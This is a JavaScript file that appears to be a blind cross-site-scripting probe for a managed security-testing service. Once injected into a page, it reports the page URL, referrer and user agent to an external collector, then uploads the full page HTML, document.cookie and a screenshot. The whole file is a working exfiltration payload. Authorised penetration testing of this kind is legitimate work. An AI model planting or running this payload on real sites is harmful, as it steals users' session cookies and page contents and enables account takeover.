/* Managed Labbit XSS probe. This script reports its own execution; it cannot
   independently prove which application input caused the execution. */
(() => {
  "use strict";
  const probeId = __PROBE_ID_JSON__;
  const base = __COLLECTOR_BASE_JSON__;
  const fireUrl = `${base}/fire/${probeId}`;
  const evidenceUrl = `${fireUrl}/evidence`;

  // Preserve compatibility with the existing controlled-browser XSS verifier.
  window[probeId] = 1;

  const eventId = (() => {
    try {
      const bytes = new Uint8Array(16);
      crypto.getRandomValues(bytes);
      return Array.from(bytes, byte => byte.toString(16).padStart(2, "0")).join("");
    } catch (_) {
      return Array.from({ length: 32 }, () =>
        Math.floor(Math.random() * 16).toString(16)).join("");
    }
  })();
  const limited = (value, length) => String(value || "").slice(0, length);
  const metadata = {
    event_id: eventId,
    page_uri: limited(location.href, 4096),
    origin: limited(location.origin, 512),
    referrer: limited(document.referrer, 4096),
    user_agent: limited(navigator.userAgent, 1024),
    browser_time: new Date().toISOString(),
    in_iframe: window.self !== window.top,
  };

  async function post(path, body, keepalive = false) {
    const response = await fetch(path, {
      method: "POST",
      mode: "cors",
      credentials: "omit",
      cache: "no-store",
      keepalive,
      headers: { "Content-Type": "text/plain;charset=UTF-8" },
      body: JSON.stringify(body),
    });
    if (!response.ok) throw new Error(`collector ${response.status}`);
  }

  function boundedText(value, maxBytes) {
    const text = String(value);
    if (new TextEncoder().encode(text).length <= maxBytes) {
      return { text, status: "complete" };
    }
    let low = 0;
    let high = text.length;
    while (low < high) {
      const middle = Math.ceil((low + high) / 2);
      if (new TextEncoder().encode(text.slice(0, middle)).length <= maxBytes) {
        low = middle;
      } else {
        high = middle - 1;
      }
    }
    return { text: text.slice(0, low), status: "partial" };
  }

  async function screenshot() {
    if (typeof html2canvas !== "function") {
      throw new Error("html2canvas unavailable");
    }
    const root = document.documentElement;
    const width = Math.max(root.scrollWidth, window.innerWidth, 1);
    const height = Math.max(root.scrollHeight, window.innerHeight, 1);
    const scale = Math.min(1, 16000 / width, 16000 / height,
      Math.sqrt(8000000 / (width * height)));
    const capture = html2canvas(root, {
      backgroundColor: null,
      logging: false,
      useCORS: true,
      allowTaint: false,
      width,
      height,
      windowWidth: width,
      windowHeight: height,
      scale,
    });
    let canvas = await Promise.race([
      capture,
      new Promise((_, reject) => setTimeout(() =>
        reject(new Error("capture timeout")), 10000)),
    ]);
    let dataUrl = canvas.toDataURL("image/png");
    let reduced = scale < 1;
    for (let attempt = 0; attempt < 3 && dataUrl.length > 6800000; attempt++) {
      const smaller = document.createElement("canvas");
      smaller.width = Math.max(1, Math.floor(canvas.width * 0.7));
      smaller.height = Math.max(1, Math.floor(canvas.height * 0.7));
      smaller.getContext("2d").drawImage(canvas, 0, 0,
        smaller.width, smaller.height);
      canvas = smaller;
      dataUrl = canvas.toDataURL("image/png");
      reduced = true;
    }
    if (dataUrl.length > 6800000) throw new Error("image too large");
    return { dataUrl, status: reduced ? "partial" : "complete" };
  }

  // The small fire event is committed before DOM/screenshot collection begins.
  post(fireUrl, metadata, true).then(async () => {
    if (document.readyState === "loading") {
      await new Promise(resolve => document.addEventListener(
        "DOMContentLoaded", resolve, { once: true }));
    }
    const evidence = {
      event_id: eventId,
      capture_status: {},
      capture_errors: {},
    };
    try {
      const value = boundedText(document.documentElement.outerHTML, 1900000);
      evidence.dom = value.text;
      evidence.capture_status.dom = value.status;
    } catch (error) {
      evidence.capture_status.dom = "failed";
      evidence.capture_errors.dom = limited(error && error.message, 200);
    }
    try {
      const value = boundedText(document.cookie, 12000);
      evidence.cookies = value.text;
      evidence.capture_status.cookies = value.status;
    } catch (error) {
      evidence.capture_status.cookies = "failed";
      evidence.capture_errors.cookies = limited(error && error.message, 200);
    }
    // Keep the DOM/cookie upload independent of the larger screenshot upload.
    await post(evidenceUrl, evidence).catch(() => {});
    const imageEvidence = {
      event_id: eventId,
      capture_status: {},
      capture_errors: {},
    };
    try {
      const result = await screenshot();
      imageEvidence.screenshot_data_url = result.dataUrl;
      imageEvidence.capture_status.screenshot = result.status;
    } catch (error) {
      imageEvidence.capture_status.screenshot = "failed";
      imageEvidence.capture_errors.screenshot = limited(error && error.message, 200);
    }
    await post(evidenceUrl, imageEvidence);
  }).catch(() => {
    // A blocked callback does not undo the existing in-page execution marker.
  });
})();
